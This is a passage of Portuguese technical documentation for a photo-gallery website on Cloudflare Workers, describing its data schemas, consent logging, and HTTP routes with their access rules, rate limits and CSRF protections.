A gravação recusada por ser a segunda no mesmo segundo (o limite do KV por chave, 429) espera e tenta de novo. O site público segue lendo só o KV. Sem o objeto, grava-se como antes, com registro em `problems` do healthz. Texto gravado à mão no painel da Cloudflare não tem número e vale como está.

### Schema de um evento

```js
{
  id: "16 bytes hex",            // generateId()
  slug: "meu-evento-2025",       // [a-z0-9-], 1..60, validado por validateSlug (fora de RESERVED_SLUGS)
  title: "string ≤ 200",
  longDescription: "string ≤ 5000",
  photos: ["url1", "url2", ...],  // até 6, cada uma string ≤ 2000, https-only depois do toHttps()
  thumbnailUrl: "url1",           // sempre = photos[0] || legado
  driveUrl: "https://drive.google.com/drive/folders/...", // string ≤ 2000
  driveUrlInstagram: "https://drive.google.com/drive/folders/...", // opcional — pasta já redimensionada p/ Instagram — string ≤ 2000
  driveUrlVideos: "https://drive.google.com/drive/folders/...", // opcional — só os vídeos (atalho de quem já baixou as fotos; os vídeos seguem também na pasta principal). Liga a opção "Só os vídeos" no portão e o selo "Vídeos" na galeria — string ≤ 2000
  youtubeId: "dQw4w9WgXcQ",       // opcional — só o ID (11 chars), extraído do link que o painel manda (youtubeIdFrom). Toca no topo da página no lugar das fotos de capa; o player (youtube-nocookie) só carrega no clique. A capa pede a miniatura de 1280 px e volta para a de 480 se o vídeo não tiver a grande (conferirCapaDeVideo, em ui/event.js)
  date: "YYYY-MM-DD",             // ou "" — validado contra regex
  eventCredits: "string ≤ 200",   // exibido como "Em colaboração com: <valor>" (instituição, fotógrafo colaborador ou projeto)
  projectUrl: "string ≤ 2000",
  visible: true,                  // se false, some da galeria pública
  comingSoon: false,              // se true, esconde fotos e troca botão por "As fotos virão em breve"
  status: "em-edicao" | "em-revisao" | "entregue" | "arquivado",
  accessType: "public" | "private" | "family", // declaração extra exigida no gate do Drive para private/family
  category: "string",             // alimenta os filtros da galeria e do dashboard; lista gerenciável em Config
  internalNotes: "string ≤ 5000", // só visível no dashboard
  pinned: false,                  // se true, vira card destacado (max 1 por vez — auto-desafixa outros)
  photosAlert: {
    active: false,
    addedAt: ISO date string | null,
    expiresAfterHours: 24,
    kind: "fotos" | "videos"      // só o texto do banner: "Novas fotos" / "Novos vídeos adicionados"
  },
  createdAt: ISO date string,
  updatedAt: ISO date string      // só presente após primeiro update
}
```

### Schema de uma solicitação de remoção

```js
{
  id: "16 bytes hex",
  eventSlug: "string",
  eventId: "string",              // o projeto, mesmo que o endereço mude (ausente em pedidos antigos, que se acham pelo slug)
  eventTitle: "string",           // snapshot do título na hora da request
  method: "number" | "url" | "upload",
  value: "Foto nº 12" | "https://..." | null,
  email: "string",
  phone: "string",
  message: "string ≤ 1000",
  fileName: "string" | null,      // só para method = "upload"
  fileBase64: null,               // apagado antes de persistir no KV (vai só no e-mail)
  // só no pedido feito pela galeria (method = "galeria"):
  fotoId, fotoNome, motivo, prioridade, ocultada, capSlug, capitulo, desfecho,
  fotoMedidas: [largura, altura, bytes],   // 6.22.0: acha a cópia mesmo que a foto já tenha saído da pasta
  resolved: false,
  createdAt: ISO,
  resolvedAt: ISO | undefined,
  emailStatus: "sent" | "skipped..." | "error: ...",
  confirmEmailStatus: "sent" | null | "error: ..." | "skipped: ...",   // skipped: sem chave do Resend ou teto do dia
  resolvedEmailStatus: "sent" | null | "error: ..." | "skipped: ..."
}
```

**Uma chave por pedido (v2.0, #198).** Até a v2.0 os pedidos moravam num array
único, regravado inteiro por cinco caminhos (envio, carimbo dos e-mails,
resolver, poda, restore) — e o KV é *last-write-wins*: dois pedidos no mesmo
instante, ou um pedido chegando durante um "resolver", e a gravação de depois
apagava do painel o registro de antes. Hoje criar não lê nada, resolver mexe só
no próprio registro, e nada regrava o que não é seu. Detalhes que valem saber:

- **A lista** (`listaPedidos()` em `src/pedidos.js`) lista as chaves por prefixo
  e lê os registros em **lotes de até 100** (`get(chaves[])` — uma operação do
  KV por lote; o plano gratuito permite 1000 por invocação).
- **O carimbo dos e-mails** é a segunda escrita na mesma chave, e o KV só aceita
  **uma escrita por segundo na mesma chave** (a segunda volta 429). O envio
  espera o resto dessa janela antes de carimbar — a resposta do formulário
  demora até ~1 s a mais, e o registro do painel diz se o aviso saiu.
- **Poda**: o cron diário apaga os **resolvidos** há mais de 180 dias. Do que removeu
  uma foto fica `soAFoto()` (6.28.0, #519): a foto, o projeto e as datas, com
  `soFoto: true` e sem nada de quem pediu. É o que todas as travas consultam (o olho,
  o backup, o envio, a pasta e o "Ainda no ar"), e não aparece em Pedidos a não ser
  que a foto volte ao ar. Pendente
  nunca sai, e registro ilegível também não (não se apaga dado de titular que
  não se conseguiu ler).
- **Lembrete (6.21.0, #499)**: o site promete responder em até 15 dias
  (`PEDIDO_PRAZO_DIAS`; de menor de idade, em 48 h, `PEDIDO_PRAZO_MENOR_DIAS`; a
  política, os formulários e o guia dos direitos dizem o mesmo, e
  `tests/pedidos-lembrete.test.js` confere). Às 12:00 UTC (9h em São Paulo),
  `lembraPedidosParados()` manda ao dono no máximo um e-mail por dia quando algum
  pedido faz 3, 7, 10, 13 ou 15 dias (de menor de idade: 1, 2, 3, 5, 7, 10, 13 e
  15) e, passado o prazo, a cada 5. Não guarda estado: conta os dias de calendário
  em São Paulo e roda uma vez por dia. O mesmo e-mail acusa a foto removida a
  pedido que ainda aparece em algum projeto, e aí sai todo dia até alguém resolver.
  A que saiu do site e continua no Drive não gera aviso (6.36.2): ela fica guardada
  lá por decisão do dono.
  Nada de quem pediu vai nele: só o projeto e as datas.
- **Restore**: até 500 pedidos novos por arquivo (uma escrita cada, contra a
  cota de 1000/dia da conta), pendentes primeiro; id que já existe é pulado, e
  restaurar o mesmo arquivo de novo continua de onde parou.
- **A migração do array antigo** roda no cron diário: copia o que falta (sem
  sobrescrever registro próprio, que é mais novo), e só apaga o array depois de
  todo pedido dele ter a sua chave. Até lá o painel lê os dois juntos. Nenhuma
  rota GET escreve no KV.

### Tabela D1 `image_use_consent`

Banco `CONSENT_DB` (D1/SQLite). Uma linha **append-only** por aceite: o acesso ao Drive (aceite dos Termos / autorização de uso de imagem) e, com `drive_target` próprio, o envio de fotos (`envio`), a busca pelo rosto (`rosto`, `rostosair`) e o pedido de acesso a um evento só para a turma (`acesso`, gravado **sem** IP, localização, User-Agent nem origem: a Privacidade promete que o pedido não guarda IP):

```
id, created_at, event_slug, event_title, drive_target, access_type, terms_version,
terms_hash (SHA-256 do texto exato dos Termos), consent_text, declaration_text, consenter_name,
turnstile_ok, ip, country, region, city, timezone, asn, as_org, colo,
user_agent, accept_language, referrer, page_url
```

Coletado server-side em `handleDriveLink` (`POST /api/drive-link`) a partir de `request.headers` + `request.cf` — sempre com os textos canônicos do servidor (`TERMS_VERSION`/`CONSENT_LABEL`/declaração), nunca o que o client mandar. Exportável em CSV por `GET /api/consent/export` (auth). Retenção de ~5 anos via cron diário (`pruneOldConsent`).

---

## Rotas HTTP

Roteador único em `src/index.js`, baseado em cadeia de `if`s. Ordem importa — a regex `/^\/([a-z0-9][a-z0-9-]*)$/` que casa páginas de evento é **a última**, para não capturar `/dashboard`, `/suporte`, etc.

### `HEAD` — antes de qualquer roteamento

Toda rota da tabela abaixo casa com `method === 'GET'`. Um `HEAD` atravessaria a
cadeia inteira sem casar com nada e cairia no 404 — `GET /` respondendo 200 e
`HEAD /` respondendo 404 na **mesma URL**.

Isso não é detalhe de especificação. Monitor de uptime, verificador de link e
parte dos crawlers pedem `HEAD` exatamente para não baixar o corpo; para todos
eles o site inteiro estaria fora do ar. Foi assim que o smoke test do deploy
falhou pela primeira vez — ele lê cabeçalhos com `curl -sI`, recebeu a página de
erro e acusou a CSP, quando a causa era o método.

Por isso o `HEAD` é resolvido **antes** do roteador: a requisição é refeita como
`GET`, passa pelo roteamento normal, e só o corpo é descartado. Custa a mesma
leitura de KV que um `GET`, o que é o certo — a promessa do `HEAD` é que os
cabeçalhos sejam os do `GET`, e cabeçalho montado sem passar pelo handler mente
sobre status e tipo. Paridade coberta por teste e pelo smoke test do deploy.

### Portão de CSRF — antes do roteamento

A **primeira** coisa que roda, antes de qualquer `if (path === …)`: todo método
que não seja GET/HEAD passa por `isCrossSiteRequest()` e leva 403 se vier de
fora da origem.

A posição **é** o controle. Espalhado pelos handlers, ele viraria um item que
cada rota nova precisa lembrar de chamar — e o esquecimento não quebra nada, só
deixa a rota desprotegida em silêncio. Um teste de estrutura na CI garante que
ele continua antes do roteamento.

Por que não bastava o `SameSite=Strict` do cookie:

1. **`SameSite` é escopo de *site*, não de origem.** Qualquer coisa capaz de
   servir conteúdo em outro host de `lucafchala.com` é "same-site" e recebe o
   cookie normalmente. Por isso a checagem recusa também `Sec-Fetch-Site: same-site`.
2. **`SameSite` protege o cookie, não os endpoints sem cookie nenhum** —
   `/api/removal-request`, `/api/suporte`, `/api/drive-link` — que um site
   terceiro poderia acionar em nome de um visitante.

Ausência de sinal (nem `Sec-Fetch-Site` nem `Origin`) passa de propósito: quem
não manda nenhum dos dois não é browser, e um não-browser não sofre CSRF — ele
já controla a própria requisição. Bloquear por ausência custaria
compatibilidade sem comprar segurança.

### Públicas

| Método | Path | Função | O que faz |
| --- | --- | --- | --- |
| GET | `/` | `handleGallery` | HTML da galeria com cards de todos os eventos `visible !== false`, ordenados por pinned + data desc |
| GET | `/<slug>` | `handleEventPage` | HTML do projeto (página de entrega). Incrementa `views:<slug>` em `ctx.waitUntil`. O link do Drive **não** é embutido nesse HTML — só chega ao cliente via `/api/drive-link`, depois do gate |
| GET | `/suporte` | `supportHTML()` | Página de contato com WhatsApp + e-mail + formulário |
| GET | `/privacidade` | `privacyHTML()` | Política de Privacidade (LGPD) |
| GET | `/termos` | `termsHTML()` | Termos de Uso + autorização de uso de imagem |
| GET | `/legal`, `/compliance` | `legalHTML` | **Central de Transparência** — hub que reúne privacidade, termos, política de segurança, o resumo do que é feito com cada dado, a documentação de conformidade (`docs/legal/`) e os endpoints legíveis por máquina. Existe para que o rodapé precise de **um** link jurídico em vez de dois, sem esconder nada — a página mostra mais do que os dois links soltos mostravam. Estática, sem script |
| GET | `/legal/<slug>` | `docHTML` | Página própria de cada documento de conformidade, renderizada do markdown de `docs/legal/` (e do `SECURITY.md`). Slug desconhecido → 404, nunca uma página vazia. Estática, sem script. Ver [Páginas dos documentos legais](#páginas-dos-documentos-legais) |
| GET | `/sobre` | `aboutHTML()` | Bio curta, como funciona o trabalho, contato |
| GET | `/equipamentos` | `gearHTML()` | Lista de equipamento fotográfico |
| GET | `/contas`, `/contas.csv` | Prestação de contas das doações (v6.11.0), no site e no domínio do álbum. 404 até o dono publicar (ele, logado, vê a prévia); as doações saem só somadas |
| GET | `/manifest.json` | `handleManifest` | Manifest PWA |
| GET | `/vendor/<nome>.<hash>.(js\|css)` | `handleVendor` | Bibliotecas vendorizadas (hoje, o PhotoSwipe da galeria própria). Busca **exata** no mapa de `src/content/vendor.js`; cache `immutable` de um ano, seguro porque o nome leva o hash do conteúdo |
| GET | `/icon.svg` | `handleIcon` | Ícone SVG inline (rect 256x256 com "f." centralizado) |
| GET | `/api/recentes` | `handleRecentes` | As 5 galerias mais recentes em JSON (`{galerias:[{slug, titulo, data, url, destaque, emBreve}]}`), na ordem da galeria (fixados primeiro) e com o filtro do sitemap (sem ocultos nem `private`/`family`). **CORS aberto** (como o do destaque, `/api/destaque`) (`Access-Control-Allow-Origin: *`, CORP `cross-origin`, `max-age=300`): quem lê é o widget "Galerias recentes" da home lucafchala.com, que assim mostra projeto novo sem ninguém editar o HTML de lá. Só leitura, nenhum campo além do que o widget desenha (nada de Drive, capa ou tipo de acesso) — mudar o formato quebra a home, então mude os dois juntos |
| GET | `/sitemap-galerias.xml` | `handleSitemapGalerias` | Índice (sitemapindex) dos sitemaps de imagens, um por galeria indexável. Só lê a lista de eventos |
| GET | `/sitemap-galeria-<slug>.xml` | `handleSitemapGaleria` | A URL da galeria com até 1000 `<image:image>` (`/f/<id>/1600`, no domínio da galeria, sem as ocultas) e o `lastmod` do evento. No domínio do álbum, `/sitemap.xml` responde o mesmo (6.18.2). Custa o mesmo que uma visita à galeria (a listagem de 10 min); Drive fora → 503 com `Retry-After`; galeria não indexável → 404 |
| POST | `/api/removal-request` | `handleRemovalRequest` | Recebe solicitação de remoção (rate-limit: 20/h por IP — `FORM_LIMIT_PER_HOUR`), envia e-mails, persiste |
| POST | `/api/track-drive` | `handleTrackDrive` | Incrementa `drive_clicks:<slug>` (balde por IP: 1000 de rajada, 200/h — ver "Rate limiting") |
| POST | `/api/drive-link` | `handleDriveLink` | **O único lugar que devolve o link real do Drive.** Valida o Turnstile no servidor (fail-closed, 403 se falhar), o slug, o aceite dos Termos (+ declaração quando exigida), balde de fichas por IP (429 com `Retry-After` em segundos — dimensionado para o público de um evento atrás do mesmo Wi-Fi/NAT, ver "Rate limiting") — e grava o aceite em D1 (best-effort, no-op sem D1), com `turnstile_ok` = 1 (Turnstile), 0 (`noscript`) ou 2 (código por e-mail). Três caminhos: token do Turnstile, `noscript` (Turnstile bloqueado) e `email` (+ `emailToken`/`emailCode` de `/api/drive-code`). No caminho `noscript`, depois da gravação, conta os projetos distintos do IP em 24 h e alerta o dono a partir de 5 (#147). Em álbum `family`/`private`, só nesse caminho (#146): exige `name` (400 com `campo: "nome"`) e para no 3º álbum restrito distinto do IP em 24 h (403 com `usarEmail: true` — a página abre o código por e-mail) |
| POST | `/api/drive-code` | `handleDriveCode` | **Último recurso do gate:** manda um código de 6 dígitos para o e-mail informado e devolve um token HMAC sobre (slug, código, 15 min) que não contém o código — nada é guardado. Exige o nonce da página. Recusa apelido `+etiqueta` (400, com a saída); pontos do Gmail e `googlemail.com` contam como um endereço só (`emailCanonico()`). Limites: balde por IP, 3/h por endereço (hash do endereço canônico), 40/dia na conta (503 + WhatsApp quando acaba). 503 sem `SIGNING_SECRET` ou `RESEND_API_KEY` |
| POST | `/api/perf` | `handlePerfBeacon` | Beacon de performance (Web Vitals) enviado por `navigator.sendBeacon`, amostrado a 10% no cliente. Responde sempre `204` sem corpo, inclusive para payload inválido — é fire-and-forget e nunca pode 500. **Não escreve em KV** (a cota de escrita é reservada para eventos/sessões/consentimento): o destino é log estruturado, a contagem por dia no Durable Object `desempenho` (`somaDesempenho`, no máximo 120 somas por minuto e isolate; é o que o painel lê) e o dataset `fotos_perf` do Analytics Engine (binding `PERF`; as prévias gravam em `fotos_perf_previa`, e sem o binding nada quebra). Sem rate-limit por KV (custaria mais que o beacon economiza); um beacon com `Origin` de outro site é descartado |
| POST | `/api/csp-report` | `handleCspReport` | Coletor das violações da CSP aplicada (a estrita, #126). Serve a dois fins: ver em produção o que nenhum roteiro de navegador alcança (um script novo que escapou do nonce; a extensão de navegador de um visitante é ruído conhecido), e detectar tentativa de XSS — um relatório apontando para script que ninguém colocou ali chega antes de qualquer reclamação. **Não escreve em KV** (mesma razão do `/api/perf`): vai para log estruturado. Amostrado a 20% e limitado a 8 KB no servidor, porque quem chama este endpoint não somos nós |
| POST | `/api/suporte` | `handleSupportRequest` | Envia e-mail do formulário de suporte (rate-limit: 20/h por IP — `FORM_LIMIT_PER_HOUR`) |
| GET | `/api/healthz` | `handleHealthz` | `{contrato, ok, kv, events, d1, …}` (+ `kvLatencyMs`, `cron`, `config`, `versaoSite`, `versao`, …; 2 leituras de KV) — usado pelo CI e pelo dashboard de status; contrato em `docs/healthz-contrato.json` |

### Evento só para a turma (v6.3.0)

Guia em [`docs/ALBUM.md`](./ALBUM.md), "Evento só para a turma"; código em `src/acesso.js`, `src/acesso-prova.js` e `src/ui/acesso.js`. Todo POST passa pelo portão de CSRF acima. "Quem aprova" é o dono (sessão do painel) ou a editora do álbum pai (`autorizaNoAcesso`); sem isso, 401/404, e o D1 desligado dá 503.

| Método | Path | Quem | O que faz |
| --- | --- | --- | --- |
| GET | `/<slug>` no domínio do álbum (no site principal, `/galeria/<slug>` leva até lá) | qualquer um | Sem o cookie de acesso, a tela do cadeado (`respondeCadeado`): o pedido em etapas, "aguardando", "recusado" ou "fora do ar"; `no-store`, `noindex`, e só ela com `Permissions-Policy: camera=(self)`. Com o cookie, a galeria. O aparelho aprovado que volta com o cookie do pedido recebe o de acesso (303), de novo se a primeira resposta se perdeu |
| POST | `/api/acesso/pedir` | qualquer um | `{slug, nome, recado, quadros: [3 JPEG base64], desafio, aceite, form_token, turnstileToken, company_website}`. Isca, desafio no escopo do token do formulário (`acesso:<slug>:<desafio>`), 300/h por IP, Turnstile, aceite, nome, três quadros JPEG de até 400 KB, teto de 500 pendentes por projeto. Grava os quadros no R2 e o pedido no D1, o aceite em `image_use_consent` (`drive_target = 'acesso'`, **sem IP nem dado da conexão**) e o cookie `pedido_<slug>`. Com `busca: true`, procura o rosto na coleção da festa (Rekognition) e, se achar, aprova na hora: devolve `{ok, aprovado, fotos, minhas}` e o cookie de acesso. Sem `busca`, não chama a AWS |
| POST | `/api/acesso/desistir` | quem pediu | Formulário comum com `slug`, sem script; o aparelho é reconhecido pelo cookie do pedido. Apaga os três quadros e o pedido que ainda espera (6.31.0, #528) e volta (303) à página do evento com `?pedido=cancelado`, ou `falhou` se o R2 recusou (aí nada some). Já decidido: volta sem mexer em nada, e a página mostra a decisão |
| POST | `/api/acesso/sair` | quem entrou | "Sair deste aparelho" (6.33.0, #533), do evento da turma e dos projetos com senha, código ou aprovação. Formulário comum com `slug`. Apaga os cookies `acesso_`, `pedido_` e `ctrl_` do projeto, libera a vaga do aparelho aprovado e responde com a página que limpa o navegador (`respondeLimpando`: 200 com `Clear-Site-Data: "storage"` e script; o Safari ignora o cabeçalho num 303, 6.35.2) e segue para a página do evento com `?saiu=1` |
| POST | `/api/limpa-cache` | quem acabou de sair | 204 com `Clear-Site-Data: "cache"`, chamado em segundo plano pela página da saída (e pela do painel). Junto com ela, a pessoa esperava o navegador percorrer tudo o que tem guardado, de todos os sites (6.35.3) |
| GET | `/acesso` (domínio do álbum) e `/acesso/<slug>` | quem aprova | A página dos pedidos (sem login, no domínio do álbum leva a `/entrar`; no site, ao `/dashboard`). Os dados vêm de `/api/acesso/painel` |
| GET | `/api/acesso/painel?slug=` | quem aprova | `{limite, busca, pendentes (até 500, com conferencia, desafio e podeProcurar), pessoas, lista, naoPediram}`; `no-store` |
| GET | `/api/acesso/selfie/<slug>/<id>[?q=2\|3]` | quem aprova | Um quadro de um pedido pendente (1 sem `q`). `no-store, private`, CORP `same-origin` |
| POST | `/api/acesso/decidir` | quem aprova | `{slug, id, decisao: 'aprovar'\|'recusar'}`. Apaga os três quadros. 409 se o pedido já foi decidido (inclusive pelo outro, ao mesmo tempo) ou se o nome está no limite de aparelhos |
| POST | `/api/acesso/conferido` | quem aprova | `{slug, id}` — "Está certo" num liberado sozinho: os quadros saem do R2 |
| POST | `/api/acesso/conferir` | quem aprova | `{slug, id}` — "Procurar nas fotos da festa": o quadro de frente vai à Rekognition (uma `SearchFacesByImage` na coleção da festa e a saída no álbum pai; nunca `IndexFaces`) e o resultado fica no pedido. Resposta firme gravada não paga de novo. 409 com a busca pelo rosto desligada no projeto, 503 sem as chaves da AWS, 429 acima de 120/h por IP ou 1000/dia no site |
| POST | `/api/acesso/liberar` | quem aprova | `{slug, aparelho}`: o aparelho perde o acesso e sai do limite da pessoa |
| POST | `/api/acesso/cancelar` | quem aprova | `{slug, pessoa}`: a pessoa perde o acesso em todos os aparelhos (em até 30 s) |
| POST | `/api/acesso/lista` | quem aprova | `{slug, nomes}`: a lista de formandos, colada como vier (`normalizaLista`) |
| POST | `/api/acesso/fechar-todos` | quem aprova | `{slug, confirma: "FECHAR"}` (400 sem a confirmação): sobe `acessoGeracao`, cancela todo mundo no D1 e pausa a liberação automática (`acessoAutoPausado`) |
| POST | `/api/acesso/religar` | dono | `{slug}`: religa a liberação automática que o "Fechar todos" pausou |

### Rotas da 6.8.0

Todo POST passa pelo portão de CSRF. Guia do controle de acesso: `RETOMADA.md` §5.30.

| Método | Path | Quem | O que faz |
| --- | --- | --- | --- |
| POST | `/api/entrada/senha` | qualquer um | `{slug, senha, form_token, turnstileToken}`: confere a senha do projeto e, se certa, põe o cookie `ctrl_<slug>`. Só a senha errada gasta o limite |
| POST | `/api/entrada/codigo` | qualquer um | `{slug, email, form_token, turnstileToken}`: pede o código de 6 dígitos. A resposta é igual com o e-mail na lista ou fora dela (token HMAC sem o código); o envio roda em `waitUntil` |
| POST | `/api/entrada/confirmar` | qualquer um | `{slug, email, code, token}`: troca o código (10 min, 5 tentativas) pelo cookie `ctrl_<slug>` |
| GET | `/api/lancamento/<slug>.ics` | qualquer um | O lembrete do lançamento marcado, para a agenda (só com a contagem ligada) |
| POST | `/api/galeria/faixa` | dono | A foto marcada (ou desmarcada) na faixa da página do projeto (`faixaFotos`, até 24) |
| GET | `/api/metrics/fotos` | dono | As 10 fotos mais baixadas (total e 90 dias) |
| GET | `/dashboard/relatorio/<slug>` | dono | O relatório do projeto para o cliente (A4, para imprimir ou salvar em PDF) |
| GET | `/painel.<hash>.js` e `/galeria-extra.<hash>.js` | qualquer um | O JS do painel e a folha de download da galeria, imutáveis e minificados (`npm run build:min`) |

Campos novos do projeto (todos em `DEFAULT_EVENT`): `controleSenha`/`controleEmail`/`controleAprovacao` e `controleDias`, `disponivelAte`, `lancarContagem`, `faixaFotos`, `galeriaAjusteHorario`, `buscaLeituras`.

### Autenticadas (cookie `__Host-session` válido)

| Método | Path | Função |
| --- | --- | --- |
| GET | `/dashboard` | Painel ou tela de login |
| POST | `/dashboard/login` | Recebe form, valida a senha (503 "Painel não configurado" sem hash e sem `ADMIN_PASSWORD`), cria sessão. Pelo `workers.dev` de produção, sem segundo fator, recusa até a senha certa |
| POST | `/dashboard/logout` | Deleta sessão no KV + cookie expirado |
| POST | `/api/sessions/revoke-others` | "Sair dos outros aparelhos" (Ajustes → Conta): encerra a sessão do painel em todos os aparelhos menos o atual, gravando o marcador `admin_sessions_corte` |
| POST | `/api/events` | Criar evento |
| PUT | `/api/events/<id>` | Atualizar evento (parcial; só campos enviados) |
| DELETE | `/api/events/<id>` | Excluir evento e deletar `views:<slug>` |
| POST | `/api/events/bulk-category` | Aplica uma categoria a vários eventos de uma vez (`{ids, category}`) — dashboard exige confirmação digitada antes de chamar |
| POST | `/api/events/bulk-access` | Aplica um `accessType` a vários eventos de uma vez (`{ids, accessType}`) — mesma confirmação digitada |
| GET | `/api/metrics` | Lista [{slug, title, views, driveClicks}] ordenada por views desc |
| GET | `/api/metrics/desempenho` | p75 de LCP, INP e CLS por página e os 5 erros de JS mais comuns, 7 dias, somados no Durable Object `desempenho`: `{dias, paginas, erros}`. Valores arredondados para cima (100 ms, 10 ms, 0,01). Objeto fora, 502 |
| GET | `/api/metrics/diario?dias=N` | Série por dia (v2): `{hoje, dias, primeiroDia, projetos: {<slug>: {views[], driveClicks[]}}, gate: {noscript[], turnstile[], email[]}, gateTotal}` — vetores alinhados a `dias` (N de 1 a 180, padrão 90). UMA chamada ao Durable Object |
| GET | `/api/consent/export` | CSV do log de consentimento (D1); 503 se o D1 não estiver provisionado |
| POST | `/api/titular` | O que o site guarda sobre uma pessoa (LGPD, art. 18; 6.32.0, #531): `{nome, email, telefone}` (o que souber) → `{grupos: [{id, titulo, sobre, achados: [{id, igual, titulo, linhas}], mais}], falhas}`. Com `escolhidos` (os `id` marcados) → `{texto}`, a resposta pronta; 503 se algum lugar não respondeu, 409 se algo mudou desde a busca. Só o dono, `no-store`, e o nome não vai no endereço |
| GET | `/galeria/<slug>` | [Galeria própria](#galeria-própria) do projeto. **Álbum público: qualquer visitante**, sem login nem portão do Drive; **família/privado: só com o passe `galeria`** (cookie assinado de 12 h, preso ao caminho, emitido pelo portão do Drive; sem ele, 302 para `/<slug>`, onde está o portão, e os downloads dão 403); **"Em breve": o mesmo 404 de rota inexistente**. O dono logado sempre vê. `?atualizar=1` só relê o Drive para o dono e redireciona para o endereço limpo. **Indexada no Google** só a de álbum público e listado, vista por visitante, fora da prévia e com fotos (`galeriaIndexavel()`; ver [No Google](#no-google)); o resto leva `noindex` |
| GET | `/galeria/<slug>/baixar/<id>?v=redes\|max` | Download de uma foto, com a imagem **sem alteração** (só mudam metadados: no JPEG, a data vira a do download; em JPEG, HEIC, AVIF e nos formatos TIFF, como o DNG do iPhone, **sai a posição do GPS**, `src/sem-posicao.js`; o nome é o do Drive, ou o amigável quando o projeto liga `nomesAmigaveis`): `max` = o original da pasta do projeto, pela Drive API (chave só no servidor); `redes` = o arquivo de mesmo nome da pasta do Instagram do projeto (`driveUrlInstagram`), também pela Drive API. `<id>` é sempre o da foto na galeria; o do arquivo do Instagram sai da listagem do servidor, nunca do pedido. Foto fora da pasta do projeto, sem par no Instagram ou sem pasta do Instagram: 404 sem buscar nada (não é proxy aberto). Mesma regra de quem vê da galeria; foto oculta: 404 para o público. `Disallow` no `robots.txt` e `X-Robots-Tag: noindex` em toda resposta |
| GET | `/api/pastas?slug=<projeto>` | "Pastas e links…" do painel (401 sem sessão; 404 projeto desconhecido; `no-store`): `{slug, titulo, aprovacao, raiz, site, outras, itens, truncada, erro, soltas, soltasMais}` — `itens` são as subpastas de primeiro nível com `filhas` (as de dentro), lidas na hora por `arvoreDePastas` (`src/drive.js`; 1 chamada à raiz + 1 por subpasta, até `PAINEL_PASTAS_MAX`/`_PAGO`); Drive fora do ar devolve 200 com `raiz` e `erro`. `soltas`: fotos e vídeos direto na raiz de uma galeria por capítulos (`fotosSoltas`, 1 chamada a mais; `soltasMais` = o número é o mínimo) |
| GET | `/api/pasta-fotos?slug=<projeto>[&cap=<capítulo>][&de=<n>]` | "Escolher do Drive" do painel (#217; 401 sem sessão; 404 projeto ou capítulo desconhecido; 502 com a explicação quando o Drive falha; `no-store`): `{caps, fotos: [{id, k, nome}], total, proximo}`, em partes de `PASTA_FOTOS_POR_VEZ` (120). Usa a mesma listagem guardada da galeria, então abrir a janela não relê o Drive; sem vídeos nem ocultas. Com capítulos e sem `cap`, só `caps` vem preenchido |
| GET | `/api/qr?slug=<projeto>[&cap=<capítulo>]` | QR code do link da galeria (painel; 401 sem sessão): `{slug, url, titulo, destino, n, linhas, capitulos}`, a matriz como linhas de "0"/"1" (gerador próprio em `src/qr.js`, ISO 18004 até 213 bytes; o pior link do painel, com slugs no teto de 60, tem ~160 — `tests/qr.test.js` prende a conta); sem `cap`, projeto com capítulos devolve o índice e a lista de capítulos; o PNG e o SVG são montados no navegador do dono |
| POST | `/api/galeria/ocultar` | Oculta ou mostra uma foto da galeria (`{slug, foto, oculta}`): 401 sem sessão do painel, 400 para foto inválida ou `oculta` não booleano, 404 para projeto inexistente, 409 acima do teto de 500 (`GALERIA_MAX_OCULTAS`) ou ao mostrar de novo uma foto removida a pedido (6.26.0); devolve `{ocultas}` |
| POST | `/api/galeria/remocao` | "Pedir remoção desta foto" da galeria (visitante; `{slug, foto, email, motivo, mensagem, cf-turnstile-response, token, ts, company_website}`): confere o token do formulário, o Turnstile e as regras de acesso do álbum (família/privado exigem o passe ou o token da página dele; "Em breve" é 404), exige a foto na listagem (404) e registra o pedido no painel e por e-mail; **não oculta a foto** (o dono decide). Devolve `{ok}`; acima de 30 pedidos/IP/dia: no plano pago o pedido vai ao painel e por e-mail (no gratuito, só por e-mail) até mais 200; depois, 429 |
| GET | `/galeria/<slug>/enviar` (no domínio do álbum, `/enviar`) | Página "Mandar suas fotos" (v4.0.0, [`docs/ENVIO.md`](./ENVIO.md)): só com o envio ligado, álbum público por capítulos que o visitante pode ver e pasta de envio nos créditos; senão 404 (503 com o Drive fora). `?evento=<cap>` pré-escolhe o evento. `private, no-store`, `noindex` |
| POST | `/api/envio/passe` | `{slug, form_token, turnstileToken, aceite, nome, company_website}` → `{passe}` (HMAC, 12 h, preso ao álbum). Turnstile + declaração; o aceite vai para `image_use_consent` com `drive_target = 'envio'`. 400 com a frase do motivo; 404 com o envio desligado |
| POST | `/api/envio/inicia` | `{slug, passe, pasta, nome, tamanho, modificado, fp, assinatura}` → `{sessao, pos: 0}` (o selo) ou `{duplicada: true}`. 401 `passe`, 415 `tipo`, 413/400 `tamanho`, 400 pasta fora da lista do servidor, 400 `nome` (crédito recusado), 403 `removido` (o arquivo de uma foto removida a pedido, 6.27.0), 429 `teto`, 507 `cheio`, 503 `ocupado`/`credencial`/`pasta` |
| PUT | `/api/envio/parte?pos=<n>` | Cabeçalho `X-Envio-Sessao` (o selo), corpo = os bytes → `{pos}` (até onde o Google recebeu) ou `{feito: true}`. 409 `pos` com a posição do Google, 410 `sessao`, 415 `tipo` (primeiros bytes), 413 `parte`, 507, 503 |
| POST | `/api/envio/estado` | `{sessao}` → `{pos}` ou `{feito: true}`: onde o Google parou (a pergunta de quem volta). 410 `sessao` |
| PUT | `/api/settings/password` | Trocar senha do admin |
| PUT | `/api/settings/agenda` | Selo de agenda da galeria e da /sobre (`{texto}`; vazio apaga) — #211 |
| GET, POST | `/api/contas` | Prestação de contas (v6.11.0). GET: o livro inteiro e os totais. POST `{acao, rev, …}`: `salvar`, `apagar`, `importar` (CSV; com `substituir`, sai o que não está no arquivo), `devolvido` (o dono tirou o que tinha adiantado) ou `ajustar` (publicar e textos). As respostas trazem `totais`, `duracao` (`{ate, alem, meses, semSaldo}`) e `meta` (`{ate, custo, falta, meses, porMes}`, 6.13.0); as duas últimas são `null` sem custo que se repete. `rev` velha → 409 |
| GET | `/api/backup` | Download JSON **v3** (eventos + categorias + solicitações + registro de consentimento) |
| GET | `/api/backup/copias` | Os dias que têm cópia automática: `[{ dia, projetos }]`, do mais novo para o mais velho |
| GET | `/api/backup/copias/<AAAA-MM-DD>` | A cópia automática daquele dia, um arquivo de backup; 404 se não existe mais |
| POST | `/api/backup/restore` | Merge de backup (v1, v2 ou v3) com o KV atual (por id, mais recente vence); aceites do registro só entram se faltarem |
